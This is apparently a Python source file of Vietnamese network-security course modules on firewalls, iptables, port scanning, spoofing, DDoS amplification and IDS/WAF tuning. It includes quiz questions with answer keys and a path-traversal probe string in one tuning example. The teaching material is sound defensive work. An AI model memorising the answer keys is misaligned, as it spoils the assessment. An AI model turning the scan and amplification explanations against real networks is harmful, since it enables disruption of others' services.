# -*- coding: utf-8 -*-
"""Chặng 2 – Lõi Network Security: firewall, tấn công & DDoS, IDS/IPS & WAF, mật mã/TLS/VPN."""
from practice_lib import M, L, mcq, multi, inp, short, data, R, E, num
from practice_assets import IPT_RULES

assert round(200 * 556 / 1000, 1) == 111.2

S2_FW = M('s2-firewall', 2, 'p3', '🧱', 'Firewall & Netfilter: stateless/stateful, conntrack, iptables/nftables', 45,
          ['Phân biệt stateless / stateful / NGFW / WAF và chọn đúng loại cho từng nhu cầu',
           'Lần theo đường đi của gói trong Netfilter, đọc và sửa ruleset iptables theo thứ tự',
           'Xử lý conntrack đầy, dùng rate-limit theo nguồn và ipset cho blocklist lớn'],
          ['c1-transport', 'c1-acl'], [
    L('Các loại firewall và conntrack', r"""
| Loại | Quyết định dựa trên | Ví dụ | Điểm yếu |
|---|---|---|---|
| **Stateless** (packet filter) | Từng gói riêng lẻ: IP, port, cờ | ACL router, `established` | Không biết gói thuộc phiên nào ⇒ ACK scan/ACK flood đi qua được |
| **Stateful** | Như trên + **bảng trạng thái** kết nối | iptables `conntrack`, ASA, pfSense | Bảng state có thể bị **làm đầy** (SYN/UDP flood) |
| **NGFW** | + nhận diện ứng dụng, user, IPS, SSL inspection | Palo Alto, FortiGate | Tốn tài nguyên; vẫn phụ thuộc vào khả năng giải mã |
| **WAF** | Nội dung HTTP (tầng 7) | ModSecurity, Cloudflare | Chỉ bảo vệ web |

### conntrack trên Linux
- Mỗi luồng có một entry (5-tuple, trạng thái, timeout). Trạng thái theo góc nhìn của Netfilter:
  - **NEW**: gói đầu tiên của luồng;
  - **ESTABLISHED**: đã thấy traffic ở **cả hai chiều**;
  - **RELATED**: luồng phụ của một luồng đã có (ví dụ FTP data, ICMP lỗi);
  - **INVALID**: không khớp với luồng nào (ví dụ ACK không thuộc phiên nào) ⇒ nên **DROP**;
  - **UNTRACKED**: luồng được đánh dấu NOTRACK ở bảng raw.
- Dấu hiệu bảng đầy: `dmesg` báo **`nf_conntrack: table full, dropping packet`**. Kiểm tra bằng `conntrack -C` so với `sysctl net.netfilter.nf_conntrack_max`.
- Cách xử lý:
  - tăng `nf_conntrack_max` (kèm hashsize, cần RAM);
  - **giảm timeout** (`nf_conntrack_tcp_timeout_established` mặc định 5 ngày!);
  - dùng **NOTRACK** ở bảng `raw` cho traffic không cần state (DNS server công khai, traffic tấn công đã nhận diện được);
  - đưa việc lọc SYN flood ra **trước** firewall stateful.
""", [
        mcq('w1', 'VD', 'Vì sao firewall **stateful** cho phép gói trả về của một kết nối HTTPS do máy nội bộ mở, mà không cần rule "cho phép vào các cổng ngẫu nhiên"?',
            ['Nó lưu state (5-tuple, trạng thái TCP) trong conntrack và tự cho qua gói thuộc kết nối ESTABLISHED',
             'Nó luôn cho phép mọi gói có cờ ACK đi vào, vì ACK chứng tỏ gói thuộc một kết nối hợp lệ',
             'Nó dựa vào cổng nguồn 443 của gói trả về; mọi gói từ cổng 443 đều được coi là an toàn',
             'Nó mở tạm toàn bộ dải cổng 32768–60999 trong 60 giây sau mỗi kết nối đi ra ngoài'],
            'Phương án 2 là cách làm của **ACL stateless** (`established`) – bị ACK scan/ACK flood lợi dụng. Phương án 3 là lỗ hổng kinh điển: kẻ tấn công chỉ cần đặt port nguồn 443 (hoặc 53). Stateful kiểm tra gói có khớp entry conntrack không (và Seq có nằm trong cửa sổ không).', []),
        mcq('w2', 'VDC', 'DNS resolver công khai của ISP (UDP 53, khoảng 300 000 truy vấn/giây) chạy sau iptables stateful. Giờ cao điểm `dmesg` liên tục báo `nf_conntrack: table full, dropping packet`. Giải pháp **bền vững** nhất?',
            ['NOTRACK ở bảng raw cho UDP 53 tới resolver và viết rule lọc stateless tương ứng',
             'Tăng nf_conntrack_max lên 50 triệu entry và chờ xem lỗi còn xuất hiện hay không',
             'Chuyển resolver sang TCP 53 để conntrack xử lý luồng hiệu quả hơn hẳn so với UDP',
             'Tắt hẳn iptables trên resolver vì máy chủ DNS không cần bất kỳ firewall nào'],
            '''Mỗi truy vấn UDP tạo một entry (mặc định sống khoảng 30 s) ⇒ 300k qps lấp đầy mọi bảng. DNS dạng một hỏi một đáp **không cần state** ⇒ `iptables -t raw -A PREROUTING -p udp --dport 53 -j NOTRACK` (và chiều ra tương ứng), rồi dùng rule stateless.
**Vì sao các phương án khác sai:** tăng max chỉ dời điểm vỡ và tốn RAM; ép client dùng TCP là không thực tế và còn tốn state hơn; tắt hết firewall thì lộ các dịch vụ quản trị.''',
            ['Traffic này có thực sự cần theo dõi trạng thái không?']),
    ]),
    L('Netfilter: bảng, chain, thứ tự rule', r"""
### Đường đi của gói
```
Gói vào ─► raw PREROUTING ─► (conntrack) ─► mangle PREROUTING ─► nat PREROUTING (DNAT)
          ─► [định tuyến] ─┬─► filter INPUT ─► tiến trình trên máy        (gói tới chính máy)
                           └─► filter FORWARD ─► nat POSTROUTING (SNAT) ─► ra  (gói đi xuyên qua)
Gói do máy tạo ─► raw/mangle/nat OUTPUT ─► filter OUTPUT ─► nat POSTROUTING ─► ra
```
| Bảng | Dùng để |
|---|---|
| raw | NOTRACK (xử lý **trước** conntrack) |
| mangle | Sửa header (TTL, MSS, mark) |
| nat | DNAT (PREROUTING), SNAT/MASQUERADE (POSTROUTING) |
| filter | ACCEPT / DROP / REJECT |

Hệ quả quan trọng: DNAT xảy ra **trước** định tuyến ⇒ rule trong FORWARD phải viết theo **địa chỉ đích sau khi đã DNAT** (IP nội bộ).

### Cú pháp và thứ tự
- `-A` thêm vào **cuối** chain, `-I chain N` chèn vào **vị trí N**, `-P` đặt policy mặc định.
- Rule được duyệt từ trên xuống; **dừng** ở rule đầu tiên có target ACCEPT, DROP hoặc REJECT (target LOG thì **đi tiếp** xuống rule sau).
- **DROP** (im lặng ⇒ cổng hiện là *filtered*, kẻ quét phải chờ timeout) so với **REJECT** (trả RST/ICMP ⇒ client biết ngay). Ở biên Internet thường dùng DROP; trong nội bộ dùng REJECT để ứng dụng báo lỗi nhanh.
- **nftables** là thế hệ thay thế: `table inet` lọc **cả IPv4 lẫn IPv6** trong một bộ rule, có **set/map** sẵn, cập nhật nguyên tử.
""", [
        mcq('w3', 'VD', 'Với bảng INPUT trong dữ liệu, một gói **SSH mới** từ `198.51.100.23` tới máy chủ có bị chặn không, và bởi rule nào?',
            ['Bị chặn ở rule 3 – nguồn không thuộc 10.0.0.0/8 nên rule 2 không khớp, rule 3 DROP cổng 22',
             'Bị chặn ở rule 5 – mọi gói từ 198.51.100.0/24 đều bị DROP ngay khi vào chain INPUT',
             'Được chấp nhận ở rule 1 – mọi gói TCP tới cổng 22 đều được conntrack coi là RELATED',
             'Được chấp nhận ở rule 4 – multiport bao gồm cả cổng 22 khi không khai báo giao thức'],
            'Đi lần lượt từ trên xuống: SYN mới ⇒ không phải ESTABLISHED (rule 1 không khớp) ⇒ không thuộc 10/8 (rule 2 không khớp) ⇒ **rule 3 khớp ⇒ DROP**. Kết luận "bị chặn" là đúng nhưng **lý do** là rule 3. Trong bài thi, phải chỉ đúng rule thì mới được đủ điểm.',
            ['Gói SSH mới có trạng thái conntrack gì?'], data('iptables INPUT', 'iptables.txt', IPT_RULES)),
        mcq('w4', 'VDC', 'Ý định của rule 5 là "chặn **hoàn toàn** dải 198.51.100.0/24". Ý định đó có đạt được không?',
            ['Không – rule 4 cho phép 80/443 nằm trước rule 5, nên dải này vẫn truy cập được web',
             'Có – rule 5 DROP toàn bộ giao thức của dải nguồn này nên mọi gói đều bị chặn hết',
             'Có – policy mặc định là DROP nên mọi gói từ dải này đều bị chặn, kể cả gói web',
             'Không – iptables không hỗ trợ chặn theo dải /24, bắt buộc phải dùng ipset thay thế'],
            'Lỗi kinh điển: **rule chặn nằm sau một rule cho phép rộng hơn** (shadowed). Sửa: `iptables -I INPUT 1 -s 198.51.100.0/24 -j DROP`. Nếu đang bị flood thì tốt hơn nữa là drop ở bảng `raw` (rẻ hơn, chạy trước conntrack).',
            [], data('iptables INPUT', 'iptables.txt', IPT_RULES)),
        inp('w5', 'VD', 'Viết **một** lệnh iptables chèn lên **đầu** chain INPUT: cho phép kết nối SSH (TCP 22) **mới** chỉ từ mạng `10.0.0.0/8`.',
            R(r'^(?=.*iptables)(?=.*-I\s+INPUT(\s+1)?\b)(?=.*-s\s+10\.0\.0\.0/8)(?=.*-p\s+tcp)(?=.*--dport\s+22\b)(?=.*-j\s+ACCEPT).*$'),
            'iptables -I INPUT 1 -s 10.0.0.0/8 -p tcp --dport 22 -m conntrack --ctstate NEW -j ACCEPT',
            '`-I INPUT 1` chèn lên đầu (dùng `-A` sẽ nằm **sau** các rule DROP có sẵn ⇒ không có tác dụng). `-p tcp` là **bắt buộc** trước `--dport`. `--ctstate NEW` là tùy chọn nhưng thể hiện tư duy stateful.',
            ['`--dport` chỉ dùng được khi đã khai báo giao thức.'], placeholder='iptables ...'),
        mcq('w6', 'VDC', 'Router Linux DNAT `203.0.113.5:443 → 10.0.0.20:8443`. Policy FORWARD là DROP. Rule nào trong **FORWARD** cho phép đúng luồng này?',
            ['-A FORWARD -d 10.0.0.20 -p tcp --dport 8443 -m conntrack --ctstate NEW -j ACCEPT',
             '-A FORWARD -d 203.0.113.5 -p tcp --dport 443 -m conntrack --ctstate NEW -j ACCEPT',
             '-A INPUT -d 203.0.113.5 -p tcp --dport 443 -m conntrack --ctstate NEW -j ACCEPT',
             '-A FORWARD -s 10.0.0.20 -p tcp --sport 443 -m conntrack --ctstate NEW -j ACCEPT'],
            'DNAT diễn ra ở `nat PREROUTING` – **trước** định tuyến và trước FORWARD ⇒ khi tới FORWARD, gói đã mang đích **10.0.0.20:8443**. Gói đi xuyên qua router không bao giờ đi qua INPUT. (Kèm theo đó cần một rule ESTABLISHED,RELATED cho chiều trả về.)',
            ['DNAT nằm ở hook nào, trước hay sau FORWARD?']),
    ]),
    L('Rate-limit, ipset và tham số kernel chống flood', r"""
| Module | Đếm theo | Dùng cho | Lưu ý |
|---|---|---|---|
| `-m limit --limit 10/s` | **Toàn cục** (một bucket chung) | Giới hạn log, ICMP | Kẻ tấn công dùng hết "hạn mức" ⇒ người dùng thật cũng bị chặn |
| `-m hashlimit --hashlimit-mode srcip` | **Từng IP nguồn** | Giới hạn tốc độ SYN/HTTP theo IP | Tốn RAM theo số IP |
| `-m connlimit --connlimit-above 20` | Số kết nối **đồng thời** của mỗi IP | Chống Slowloris, giữ kết nối | |
| `-m recent` | Danh sách IP vừa thấy | Chặn brute-force SSH đơn giản | |
| **ipset** `hash:ip`, `hash:net` | Tập hợp tra cứu **O(1)** | Blocklist hàng chục nghìn IP | Một rule `-m set --match-set` thay cho N rule |

Tham số kernel:
- `net.ipv4.tcp_syncookies=1`: SYN cookies khi backlog đầy;
- `tcp_max_syn_backlog`, `net.core.somaxconn`: kích thước hàng đợi;
- `rp_filter=1`: uRPF strict trên host;
- `icmp_echo_ignore_broadcasts=1`.
""", [
        mcq('w7', 'VD', 'Bạn muốn giới hạn **mỗi IP** tối đa 20 SYN/giây tới cổng 443, để một IP flood không ảnh hưởng người khác. Chọn module.',
            ['hashlimit với --hashlimit-mode srcip – mỗi IP nguồn có một bucket riêng',
             'limit --limit 20/s – một bucket chung, đủ để giới hạn tốc độ cho mọi IP nguồn',
             'connlimit --connlimit-above 20 – giới hạn số kết nối đồng thời của mỗi IP nguồn',
             'recent --update --seconds 1 – đếm số gói SYN của toàn bộ máy chủ trong mỗi giây'],
            '`limit` là bucket **chung**: một IP flood dùng hết 20/s ⇒ mọi người khác cũng bị drop (chính firewall hoàn tất DoS cho kẻ tấn công). `connlimit` đếm kết nối **đồng thời**, không đếm tốc độ. Phải đếm **theo từng nguồn** ⇒ hashlimit.', []),
        mcq('w8', 'VDC', 'Blocklist tự động có **60 000 IP**. Hiện script thêm từng rule `iptables -A INPUT -s <ip> -j DROP`, và CPU softirq tăng vọt khi có traffic. Cách làm đúng?',
            ['ipset hash:ip chứa 60 000 IP, một rule -m set --match-set ở bảng raw: tra cứu O(1) và chạy trước conntrack',
             'Gộp 60 000 IP thành một dải /8 để chỉ còn một rule iptables duy nhất cần kiểm tra',
             'Chuyển tất cả rule sang chain OUTPUT để giảm số gói phải so khớp ở chiều vào',
             'Giữ nguyên nhưng sắp xếp rule theo thứ tự IP để iptables tìm kiếm nhị phân nhanh hơn'],
            'iptables duyệt rule **tuần tự** ⇒ mỗi gói có thể phải so tới 60 000 lần. ipset dùng bảng băm ⇒ O(1). Đặt ở `raw PREROUTING` ⇒ drop trước khi tạo state. Gộp thành /8 sẽ **chặn nhầm** hàng triệu IP; iptables **không** tìm kiếm nhị phân.', []),
    ]),
], summary=r"""
- Stateful = conntrack; INVALID ⇒ DROP; bảng đầy ⇒ NOTRACK, giảm timeout, lọc trước firewall.
- Gói đi qua router: PREROUTING (DNAT) → FORWARD → POSTROUTING (SNAT). FORWARD nhìn **địa chỉ sau DNAT**.
- Rule chặn phải đứng **trước** rule cho phép rộng hơn. Rate-limit theo nguồn dùng **hashlimit**; blocklist lớn dùng **ipset**.
""")

# ======================================================================
S2_ATK = M('s2-attacks', 2, 'p3', '⚔️', 'Tấn công mạng & DDoS: trinh sát, giả mạo, phân loại DDoS và đối sách', 45,
           ['Nhận diện kiểu quét Nmap từ phản ứng gói; hiểu khi nào giả mạo IP khả thi',
            'Phân loại DDoS theo tầng/tài nguyên bị cạn, tính hệ số khuếch đại và băng thông',
            'Giải thích SYN cookies, các thuật toán rate-limit và kiến trúc Anti-DDoS nhiều lớp'],
           ['c1-transport', 'c1-route', 's2-firewall'], [
    L('Trinh sát: các kiểu quét cổng', r"""
| Kiểu | Probe | Cổng mở | Cổng đóng | Bị lọc |
|---|---|---|---|---|
| SYN `-sS` (mặc định khi có root) | SYN | SYN/ACK ⇒ máy quét gửi **RST** | RST/ACK | Không phản hồi / ICMP 3/13 |
| Connect `-sT` | SYN | SYN/ACK ⇒ **ACK** (bắt tay đủ) ⇒ RST/ACK | RST/ACK | như trên |
| FIN / NULL / Xmas `-sF/-sN/-sX` | FIN / không cờ / FIN+PSH+URG | **Không phản hồi** | RST | Không phản hồi ⇒ kết quả là *open\|filtered* |
| ACK `-sA` | ACK | RST (*unfiltered*) | RST (*unfiltered*) | Không phản hồi ⇒ *filtered* |
| UDP `-sU` | UDP | Có phản hồi hoặc im lặng | **ICMP 3/3** | Im lặng / ICMP khác |

- FIN/NULL/Xmas dựa vào RFC 793. **Windows** trả RST cho mọi cổng ⇒ với Windows, kiểu quét này cho kết quả "tất cả đều đóng".
- ACK scan **không** cho biết cổng mở hay đóng; nó dùng để vẽ **rule firewall** (stateless hay stateful).
- Dấu hiệu phát hiện: một nguồn chạm tới **nhiều cổng/nhiều host** trong thời gian ngắn, tỷ lệ RST cao, cổng nguồn cố định (SYN scan) hoặc tăng dần (Connect scan), Window=1024 (Nmap).
""", [
        mcq('k1', 'VD', 'Máy quét gửi gói chỉ có cờ **FIN** tới cổng 80 của server Linux; không nhận được phản hồi nào. Theo RFC, kết luận đúng là gì?',
            ['open|filtered – cổng mở thì im lặng, nhưng firewall drop gói cũng cho kết quả im lặng như vậy',
             'closed – cổng đóng không phản hồi các gói FIN vì không có kết nối nào để kết thúc',
             'open – không phản hồi chắc chắn là cổng mở vì firewall luôn trả về gói RST/ACK',
             'filtered – mọi gói FIN không có phản hồi đều chứng tỏ có firewall đang lọc cổng'],
            'Theo bảng: cổng **đóng** ⇒ RST; cổng **mở** ⇒ im lặng; **bị lọc** ⇒ cũng im lặng ⇒ không phân biệt được hai trường hợp sau ⇒ *open|filtered*. Firewall thường DROP (không trả RST).', []),
        mcq('k2', 'VDC', 'Xmas scan vào server **Windows** trả về RST cho **tất cả** 1000 cổng, trong khi SYN scan cho thấy 135, 445, 3389 đang mở. Giải thích?',
            ['Windows không theo RFC 793 với gói lạ: trả RST cho mọi cổng, nên Xmas scan báo sai là đóng hết',
             'Firewall Windows chặn Xmas scan và giả lập gói RST cho mọi cổng để đánh lừa máy quét',
             'Các cổng 135, 445, 3389 vừa đóng lại trong khoảng thời gian giữa hai lần quét',
             'SYN scan đã báo sai cổng mở vì Windows trả SYN/ACK cho mọi gói SYN nhận được'],
            'Đây là giới hạn đã biết của FIN/NULL/Xmas scan: chúng **chỉ tin cậy với các stack theo RFC 793** (Linux/BSD). Khi các kiểu quét cho kết quả mâu thuẫn, hãy tin SYN/Connect scan, vì bắt tay thì không giả được. Hệ quả ngược lại: thấy "RST cho mọi cổng" khi Xmas scan là một **dấu hiệu nhận diện** hệ điều hành Windows.', []),
    ]),
    L('Giả mạo (spoofing) và MITM', r"""
- **Giả mạo IP nguồn:**
  - **Dễ** với giao thức một chiều hoặc không có trạng thái (UDP, ICMP, gói SYN đơn lẻ) ⇒ là nền tảng của SYN flood và reflection.
  - **Gần như không thể** để hoàn tất một phiên TCP từ xa: kẻ tấn công không nhận được SYN/ACK nên không biết ISN của server (ISN ngẫu nhiên từ RFC 6528).
  ⇒ Tấn công tầng 7 (HTTP flood) dùng **IP thật** (botnet, proxy) ⇒ chặn theo IP **có tác dụng**, còn với SYN flood giả mạo thì **không**.
- Phòng chống giả mạo ở nguồn: **BCP 38** (ingress filtering) và uRPF tại ISP/biên.
- Các kiểu MITM theo tầng: ARP spoofing (L2) · rogue DHCP/RA · DNS spoofing/poisoning · BGP hijack (L3 toàn cầu) · SSL stripping (hạ HTTPS xuống HTTP ⇒ phòng bằng **HSTS**).
""", [
        mcq('k3', 'VD', 'Đang bị flood, đồng nghiệp đề xuất "chặn top 1000 IP nguồn". Kiểu tấn công nào thì đề xuất này **có tác dụng**?',
            ['HTTP GET flood từ botnet – request cần bắt tay TCP hoàn tất nên IP nguồn là IP thật',
             'SYN flood với IP nguồn ngẫu nhiên – chặn các IP gửi nhiều SYN nhất sẽ cắt được nguồn',
             'UDP flood giả mạo nguồn – chặn top IP giúp giảm đáng kể lưu lượng đổ về máy chủ',
             'NTP amplification – chặn các reflector là cách hiệu quả và đủ nhanh tại máy chủ'],
            '''HTTP request chỉ tới được sau khi **bắt tay hoàn tất** ⇒ IP nguồn là thật ⇒ chặn có hiệu quả (dù botnet lớn vẫn cần thêm rate-limit/challenge).
- SYN/UDP flood giả mạo: IP thay đổi liên tục ⇒ chặn top IP vô nghĩa.
- Amplification: chặn trên máy chủ thì **uplink đã nghẽn** từ trước.''', []),
    ]),
    L('Phân loại DDoS, SYN cookies, khuếch đại', r"""
### Phân loại theo tài nguyên bị làm cạn
| Nhóm | Đơn vị đo | Ví dụ | Cạn tài nguyên gì |
|---|---|---|---|
| **Volumetric** | **bps** (Gbps) | UDP flood, DNS/NTP/Memcached/SSDP/CLDAP amplification | Băng thông uplink |
| **Protocol / state exhaustion** | **pps** | SYN flood, ACK/RST flood, flood phân mảnh, ICMP flood | Bảng state firewall/LB, CPU xử lý gói |
| **Application (L7)** | **rps** (request/s) | HTTP GET/POST flood, Slowloris, HTTP/2 rapid reset, tấn công vào trang tìm kiếm/login | CPU, DB, worker và kết nối của ứng dụng |

### SYN flood và SYN cookies
- SYN flood: mỗi SYN tạo một entry **nửa mở** (SYN_RECV) trong backlog ⇒ backlog đầy ⇒ SYN thật bị drop.
- **SYN cookies:** khi backlog đầy, server **không lưu state**. Nó mã hóa thông tin vào **ISN** của SYN/ACK: timestamp, chỉ số MSS và hash(4-tuple, secret). Khi ACK quay về, server kiểm tra `Ack − 1` ⇒ cookie hợp lệ thì mới tạo kết nối.
  - Đánh đổi: chỉ mã hóa được vài giá trị MSS; mất các option (Window Scale/SACK) **trừ khi** có TCP timestamps (Linux mã hóa thêm vào đó). Không bảo vệ được khi uplink đã đầy.
- **SYN proxy** (trên firewall/anti-DDoS): thiết bị tự hoàn tất bắt tay với client, chỉ mở kết nối tới server khi client là thật.

### Amplification (reflection)
- Kẻ tấn công gửi request nhỏ với **IP nguồn = IP nạn nhân** tới hàng nghìn máy chủ mở (reflector) ⇒ phản hồi lớn đổ về nạn nhân.
- **BAF** (Bandwidth Amplification Factor) = kích thước phản hồi / kích thước request.

| Giao thức | Port | BAF tham khảo |
|---|---|---|
| DNS (ANY/DNSSEC) | 53 | 28 – 54 |
| NTP monlist | 123 | ~556 |
| SSDP | 1900 | ~30 |
| CLDAP | 389 | 56 – 70 |
| Memcached | 11211 | 10 000 – 51 000 |

Băng thông tấn công ≈ băng thông request của kẻ tấn công × BAF.
- Dấu hiệu nhận diện: **port nguồn** là port dịch vụ (53/123/1900/11211), gói lớn, bị phân mảnh, rất nhiều nguồn khác nhau.

### ACK/RST flood và Slowloris
- **ACK/RST flood**: các gói không thuộc phiên nào ⇒ firewall stateful drop vì INVALID. Thiết bị stateless thì để lọt.
- **Slowloris**: mở nhiều kết nối, gửi header **rất chậm** để giữ worker ⇒ phòng bằng timeout header/body ngắn, giới hạn số kết nối mỗi IP, reverse proxy kiểu event-driven (Nginx).
""", [
        inp('k4', 'VD', 'Kẻ tấn công điều khiển botnet gửi **200 Mbps** request NTP `monlist` (giả mạo nguồn = nạn nhân). BAF ≈ 556. Lưu lượng đổ về nạn nhân xấp xỉ bao nhiêu **Gbps**?',
            R(r'^\D*~?\s*11[01]([.,]\d+)?\s*(gbps|g)?\s*$'), '≈ 111 Gbps',
            '200 Mbps × 556 = 111 200 Mbps ≈ **111 Gbps** – vượt xa mọi uplink của doanh nghiệp ⇒ chỉ có thể lọc ở **upstream/scrubbing**. Bẫy đơn vị: kết quả ra Mbps, đề hỏi Gbps.', ['Nhân rồi đổi Mbps sang Gbps.'], placeholder='Gbps'),
        mcq('k5', 'VDC', 'Server Linux đã bật `tcp_syncookies=1`, đang chịu **SYN flood 2 Mpps** giả mạo nguồn; uplink 10 Gbps còn trống nhiều. Một số client cũ (không gửi TCP timestamps) báo tốc độ tải giảm rõ rệt trong lúc bị tấn công. Vì sao?',
            ['Khi dùng cookie mà không có timestamps, server không lưu được Window Scale/SACK của client nên thông lượng giảm',
             'SYN cookies mã hóa toàn bộ dữ liệu TCP nên CPU phải giải mã từng gói, làm chậm mọi kết nối',
             'SYN cookies khiến server bỏ qua bắt tay ba bước nên client phải gửi lại dữ liệu nhiều lần',
             'Uplink đã bị nghẽn bởi 2 Mpps SYN giả mạo nên mọi kết nối hợp lệ đều bị mất gói'],
            '''ISN chỉ có 32 bit ⇒ cookie chỉ mã hóa được timestamp, chỉ số MSS và hash. Option **Window Scale/SACK** không có chỗ để lưu nếu không có TCP timestamps ⇒ cửa sổ bị giới hạn ở 64 KB, không có SACK ⇒ chậm trên đường có RTT lớn (nhớ công thức window/RTT).
SYN cookies **không** mã hóa dữ liệu, vẫn có bắt tay ba bước; đề bài nói rõ uplink còn trống.''',
            ['ISN 32 bit chứa được những thông tin gì?']),
    ]),
    L('Kiến trúc Anti-DDoS nhiều lớp và thuật toán rate-limit', r"""
### Lọc càng sớm càng tốt
| Lớp | Công cụ | Xử lý tốt |
|---|---|---|
| ISP / upstream | RTBH, Flowspec | Volumetric (khi uplink đã nghẽn) |
| Scrubbing center (cloud/on-prem, **always-on** hoặc **on-demand**) | Phát hiện qua NetFlow/sFlow theo ngưỡng bps/pps, chuyển hướng bằng BGP | Volumetric + protocol, một phần L7 |
| Biên (router/firewall/anti-DDoS appliance) | ACL, SYN proxy, drop INVALID, giới hạn conntrack | Protocol |
| CDN / WAF / reverse proxy | Cache, **challenge** (JS/CAPTCHA), bot management, rate-limit L7 | Application |
| Ứng dụng | Cache, circuit breaker, phân trang, cấu hình chi phí truy vấn | Endpoint tốn tài nguyên (tìm kiếm, login) |

Bảo vệ origin: **ẩn IP origin**, chỉ cho phép dải IP của CDN đi vào. Nếu lộ IP origin, kẻ tấn công **đi vòng** qua CDN/WAF.

### Bốn thuật toán rate-limit
| Thuật toán | Cách hoạt động | Đặc điểm |
|---|---|---|
| **Fixed window** | Đếm theo khung cố định (mỗi phút) | Đơn giản; cho phép **gấp đôi** tại ranh giới hai khung |
| **Sliding window** | Đếm trong N giây gần nhất | Chính xác, tốn bộ nhớ hơn |
| **Token bucket** | Token được nạp đều; mỗi request tiêu 1 token; bucket có dung lượng tối đa | **Cho phép burst** tới dung lượng bucket |
| **Leaky bucket** | Hàng đợi chảy ra với tốc độ đều (Nginx `limit_req`) | **Làm phẳng** traffic; burst thì xếp hàng hoặc bị từ chối |

Geo-blocking: rẻ và nhanh trong lúc khẩn cấp, nhưng chặn nhầm người dùng hợp lệ và bị proxy/VPN vượt qua ⇒ chỉ là biện pháp tạm thời.
""", [
        mcq('k6', 'VD', 'API cho phép trung bình 10 request/giây nhưng muốn **chấp nhận burst** tới 50 request khi ứng dụng mobile đồng bộ lúc mở app. Thuật toán phù hợp nhất?',
            ['Token bucket: tốc độ nạp 10 token/giây, dung lượng bucket 50 token',
             'Fixed window: tối đa 10 request trong mỗi khung một giây cố định',
             'Leaky bucket: chảy ra đều đặn 10 request/giây, không có hàng đợi',
             'Sliding window: tối đa 10 request trong một giây gần nhất cho mỗi client'],
            'Token bucket tách **tốc độ trung bình** (rate nạp token) khỏi **độ lớn burst** (dung lượng bucket) – đúng yêu cầu. Ba phương án còn lại đều giới hạn ở 10 request trong mỗi giây ⇒ burst 50 bị từ chối.', []),
        mcq('k7', 'VDC', 'Website bị **SYN flood 6 Mpps** giả mạo nguồn. Uplink 10 Gbps chưa đầy, nhưng firewall stateful phía trước báo conntrack đầy. Ưu tiên xử lý?',
            ['SYN cookies/SYN proxy và đưa việc lọc SYN ra trước firewall stateful (anti-DDoS hoặc NOTRACK/XDP)',
             'Chặn top 1000 IP nguồn gửi nhiều SYN nhất bằng ipset trên chính firewall stateful đang đầy',
             'Kích hoạt RTBH cho IP website để bảo vệ phần còn lại của hạ tầng ngay lập tức không chờ',
             'Tăng nf_conntrack_max lên 50 triệu và chờ đợt tấn công kết thúc, không đổi kiến trúc'],
            '''Xác định **điểm nghẽn**: không phải băng thông mà là **bảng state** của firewall.
- IP giả mạo ⇒ chặn theo IP vô nghĩa (bài Giả mạo).
- RTBH tự làm sập dịch vụ khi chưa cần.
- Tăng conntrack chỉ dời điểm vỡ.
⇒ Không để SYN giả tạo ra state: SYN proxy/cookies đứng trước, hoặc NOTRACK kèm lọc SYN stateless.''',
            ['Tài nguyên nào đang cạn: băng thông, pps hay bảng state?']),
    ]),
], summary=r"""
- Quét: hãy nhìn **phản ứng sau SYN/ACK** (RST ⇒ SYN scan, ACK ⇒ Connect scan). FIN/NULL/Xmas không tin cậy với Windows.
- Giả mạo được với UDP và SYN đơn lẻ, không giả mạo được khi phải hoàn tất phiên TCP ⇒ chặn IP chỉ có tác dụng với L7.
- DDoS: bps / pps / rps; SYN cookies (đánh đổi về option TCP); BAF; lọc càng gần nguồn càng tốt; token bucket cho phép burst.
""")

# ======================================================================
S2_IDS = M('s2-ids-waf', 2, 'p3', '🛰️', 'IDS/IPS (Suricata) và WAF (ModSecurity/OWASP CRS)', 45,
           ['So sánh signature với anomaly, IDS với IPS; tính và giảm false positive',
            'Viết, đọc và tuning rule Suricata',
            'Nhận diện payload OWASP, vận hành WAF: anomaly scoring, exclusion, chống bypass'],
           ['s2-firewall', 'c1-services'], [
    L('IDS và IPS, signature và anomaly, đo chất lượng cảnh báo', r"""
| | **IDS** | **IPS** |
|---|---|---|
| Vị trí | Thụ động: nhận bản sao qua **SPAN/TAP** | **Inline** trên đường đi của traffic |
| Hành động | Chỉ cảnh báo | Có thể **drop/reset** |
| Rủi ro | Bỏ lọt nếu mirror bị mất gói | **False positive ⇒ gián đoạn dịch vụ**; cần chọn fail-open hay fail-closed |

| | **Signature-based** | **Anomaly-based** |
|---|---|---|
| Phát hiện | Mẫu **đã biết** (chuỗi, regex, đặc điểm gói) | Hành vi **lệch so với baseline** (thống kê/ML, NetFlow) |
| Mạnh khi | Exploit, malware, payload web đã biết | Zero-day, DDoS, exfiltration, hành vi bất thường |
| Yếu khi | Biến thể, mã hóa, obfuscation | **FP cao**, cần thời gian học, dễ bị "đầu độc" dần dần |

### Ma trận nhầm lẫn
- **TP** (True Positive): cảnh báo đúng một tấn công thật.
- **FP** (False Positive): cảnh báo sai trên traffic bình thường.
- **FN** (False Negative): bỏ lọt tấn công thật.
- **TN** (True Negative): không cảnh báo traffic bình thường.
- **Precision** = TP / (TP + FP): trong số cảnh báo, bao nhiêu phần trăm là thật.
- **Base-rate fallacy:** khi tấn công rất hiếm, một detector có tỷ lệ FP **rất nhỏ** vẫn sinh ra nhiều cảnh báo sai hơn cảnh báo thật ⇒ **alert fatigue**.

### Tuning theo nguyên tắc "hẹp nhất"
Suppress hoặc loại trừ theo **(rule × nguồn × đích)**. **Không** tắt rule toàn cục, **không** tăng ngưỡng cho mọi nguồn.
""", [
        mcq('n1', 'VD', 'Rule LFI sinh ra hàng nghìn cảnh báo mỗi giờ từ máy giám sát nội bộ `10.0.5.20`, máy này gọi `/health?probe=../` một cách hợp lệ. Cách tuning tốt nhất?',
            ['Suppress theo IP nguồn 10.0.5.20 cho đúng sid đó; giữ nguyên rule với các nguồn khác',
             'Tắt hẳn rule vì phần lớn cảnh báo là false positive, không còn giá trị với đội giám sát',
             'Chuyển rule từ alert sang drop để IPS tự chặn, khi đó sẽ không còn sinh cảnh báo nữa',
             'Tăng threshold lên 10 000 sự kiện mỗi giờ cho mọi nguồn để giảm số lượng cảnh báo'],
            'Áp dụng nguyên tắc **hẹp nhất** (sid × IP nguồn): `suppress gen_id 1, sig_id 9100002, track by_src, ip 10.0.5.20`. Chuyển sang drop sẽ **chặn nhầm** máy giám sát; tắt rule hay tăng ngưỡng toàn cục thì làm mù hệ thống với tấn công thật.', []),
